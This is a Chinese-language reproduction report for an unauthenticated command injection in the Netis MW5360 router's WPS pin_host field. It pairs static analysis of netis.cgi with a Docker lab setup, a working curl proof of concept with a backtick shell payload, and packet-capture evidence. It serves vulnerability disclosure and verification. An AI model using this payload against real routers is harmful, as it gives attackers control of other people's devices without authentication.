# VULN-mw5360-02-cmdinj-wps-pinhost —— Netis MW5360 V1.0.1.7563 未授权 WPS pin_host 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的 WPS setter `wps_set`（0x413d94）在 `wps_mode=pin` 时，把请求字段
  `pin_host`（0x427714）原样塞进 `RunSystemCmd("iwpriv wlan%d set_mib pin=%s", ...)`
  （格式串 0x427720），**没有任何校验**。`pin_host` 里的命令替换（反引号 / `$(...)`）会被
  shell 求值，得以在设备上执行任意 OS 命令。**CWE-78**。
- 入口：`POST /cgi-bin/skk_set.cgi`，字段
  `wps_set=ap&wps_mode=pin&wscEnabled=1&pin_host=<payload>`，未带任何 Cookie，
  `skk_get.cgi` 的 `routerState` 返回 `"login_flag":"0"` —— 未授权可达。
- 证据：
  - `evidence/VULN-mw5360-02-cmdinj-wps-pinhost.pcap` —— 70 帧真实抓包，
    sha256 `404b314f9b91bd503c81a72d2fe9cc1d7e3d61e91808907e0c4ecab8492b77ac`，
    nonce `RV-bc113ae3ef2bf943200b0830`（PCAP 原始字节中可见）
  - `poc/vuln-mw5360-02-cmdinj-wps-pinhost.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**

## 2. 前置条件与边界

- **无需认证**：PoC 全程不带 Cookie；`skk_get.cgi?...app=routerState` 返回 `"login_flag":"0"`。
  `skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）里为 `flags=1`；`IGD_GetCgiHandler`（0x407900）
  在默认 MIB 下放行（pMib+0xbe != 1 或 pMib+0xe1 == 0），该镜像默认状态即命中。
- **无需非默认配置**：容器出厂状态即可触发。
- **必须**：`wps_mode=pin`（只有 pin 分支才把 pin_host 交给 shell）；字段 `wps_set` 必须出现，
  这是 `loop_set`（0x4193b4）在 setter 表 0x43b2a0 中匹配到 "wps_set" 表项的条件。
- 触发的前提条件：设备上存在处于启用状态的 WLAN 接口（`wscEnabled=1` 设 MIB，循环按接口走）。
  默认镜像下成立；这是厂商 WPS 页面的常规参数组合（见 `js/wps.js`）。
- 与 VULN-mw5360-01 的区别：`tools_set`/`IpAddr` 那条还带一个 4 字符黑名单；这条**完全没有过滤**。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
- 容器启动：`docker run -itdP --name mw5360_cmd3 <镜像>`，
  `docker port mw5360_cmd3 80/tcp` 得宿主端口（本次抓包时 56211）
- 容器内观测（lab 特有）：`docker exec <容器> /hostbin/busybox sh -c "cat /tmp/wpsmk_<nonce>"`
  —— 镜像只 `EXPOSE 80/tcp`，PoC 用 docker exec 读 marker 文件确认命令执行。

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

docker run -itdP --name mw5360_cmd3 <镜像名>
PORT=$(docker port mw5360_cmd3 80/tcp | sed 's/.*://')

# PoC（含 4 个对照 + 触发）
python3 poc/vuln-mw5360-02-cmdinj-wps-pinhost.py --target http://127.0.0.1:$PORT

# 严格判读 + 抓包 + nonce 绑定
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-02-cmdinj-wps-pinhost.py \
     --target http://127.0.0.1:$PORT --cve VULN-mw5360-02-cmdinj-wps-pinhost \
     --iface lo0 --capture-port $PORT --max-secs 30 --update-manifest

# 手工最小复现
curl -s --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-urlencode 'pin_host=`echo${IFS}PWNED>/tmp/x`' \
  --data 'wps_set=ap&wps_mode=pin&wscEnabled=1&app=wps&wl_link=0'
docker exec mw5360_cmd3 /hostbin/busybox cat /tmp/x     # -> PWNED
```

## 5. 判定依据

### 5.1 静态（netis.cgi.mips，基址 0x400000）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 → setter 表 **0x43b2a0**（20 字节/项）：
  第 20 项 `type="wps_set"`（名字 0x4276d0），函数指针 0x413d94。
- `wps_set` 0x413d94：
  - 0x413db8 `get_form_value(params, "wps_set")`（0x4276d0）
  - 0x413dd0 `get_form_value(params, "wps_mode")`（0x4276d8）
  - 0x413de8 `get_form_value(params, "wscEnabled")`（0x4276e4）
  - 0x413ecc `strcmp(wps_mode, "pbc")`（0x4276f0）→ `RunSystemCmd("%s -sig_pbc wlan%d",
    "wscd", i)`（0x413f18，格式串 0x4276f4）
  - 0x413f28 `strcmp(wps_mode, "pin")`（0x427710）
  - 0x413f4c `get_form_value(params, "pin_host")`（0x427714）→ 直接进 `RunSystemCmd`：
    0x413f84 `RunSystemCmd("iwpriv wlan%d set_mib pin=%s" (0x427720), "skk_set.c",
    <行号 0xc5>, <wlan 索引>, pin_host)`
  - **pin_host 在这条路径上没有任何字符检查**（既没有 setTools 那样的 4 字符黑名单，也没有
    `CheckIPStr`/`CheckHEX` 之类调用）：0x413f4c 取值后一路到 0x413f84。
- 其它分支：`wps_set == "mkpin"`（0x427768）→ `RunSystemCmd("flash gen-wsc-pin")`（0x414044）；
  `wps_set == "stopwsc"`（0x427740）→ `RunSystemCmd("echo wlan%d > /tmp/wscd_cancel")`。
  `pin_host` 只在 pin 分支被用。

### 5.2 动态（本次运行）

- `repro-verify.sh` 判读：`verdict=PASS`，`exit_code=0`，`pcap_packets=70`，
  `pcap_sha256=404b314f9b91bd503c81a72d2fe9cc1d7e3d61e91808907e0c4ecab8492b77ac`，
  `nonce=RV-bc113ae3ef2bf943200b0830`
- tshark `-Y http`（6 帧 http，3 帧 urlencoded-form）：
  - frame 5/25: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` → 200
  - frame 34/39: `POST /cgi-bin/skk_set.cgi` `wps_set=ap&wps_mode=pin&wscEnabled=1&pin_host=12345670&app=wps&wl_link=0` → 200（对照）
  - frame 49/53: `POST /cgi-bin/skk_set.cgi` `wps_set=ap&wps_mode=pbc&wscEnabled=1&pin_host=<payload>&app=wps&wl_link=0` → 200（对照组：pbc 分支不碰 pin_host）
  - frame 63/67: `POST /cgi-bin/skk_set.cgi` `wps_set=ap&wps_mode=pin&wscEnabled=1&pin_host=%60echo%24%7BIFS%7DWPSPWN_RV_bc113ae3ef2bf943200b0830%3E%2Ftmp%2Fwpsmk_RV_bc113ae3ef2bf943200b0830%60&app=wps&wl_link=0` → 200
- 触发后容器内 `/tmp/wpsmk_RV_bc113ae3ef2bf943200b0830` 内容 =
  `WPSPWN_RV_bc113ae3ef2bf943200b0830`（文件名与内容均含 nonce；触发前不存在）。

## 6. 对照表

| # | 请求（不带任何 Cookie） | 结果 |
|---|---|---|
| A | `GET skk_get.cgi?...app=routerState` | 200，`"login_flag":"0"` |
| B | `POST ... wps_set=ap&wps_mode=pin&pin_host=12345670` | 200 `["SUCCESS"]`；marker **不存在** |
| C | `POST ... wps_set=ap&wps_mode=pbc&pin_host=<payload>` | 200 `["SUCCESS"]`；marker **不存在**（pbc 分支不经 pin_host） |
| D | `POST ... wps_set=ap&wps_mode=pin&pin_host=<payload>` | 200；marker **出现**，内容 `WPSPWN_<nonce>` |

对照 B/C 排除了「任何 wps_set 请求都会写文件」的解释：只有 pin 分支且 pin_host 被 shell 求值时
才出现 marker。`skk_set.cgi` 响应体无论成功或失败都是 `["SUCCESS"]`，所以判据只用文件副作用。

## 7. 没测 / 边界

- 只在 Docker 镜像（qemu-mipsel 用户态）测过，未在真机验证。
- 只测了 `wps_set=ap` + `wps_mode=pin` 这一组合。`wps_set` 其它取值分支（mkpin / stopwsc 等）
  不进 pin_host，未把它们当注入点。
- 未验证是否要求 WLAN 接口启用/存在；本镜像默认状态下可触发。真机若 WLAN 被禁用导致循环不执行，
  可能不进入该分支（未测）。
- `skk_set.cgi` 的未授权可达性依赖镜像默认 MIB，未在设过口令/HTTP 认证的配置下测。
- 未进一步利用（如用该注入写启动脚本做持久化）；只确认到「以设备权限执行任意命令」。

## 8. 参考

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- 静态依据地址见 §5.1，可按基址 0x400000 对 `/bin/netis.cgi.mips` 复算
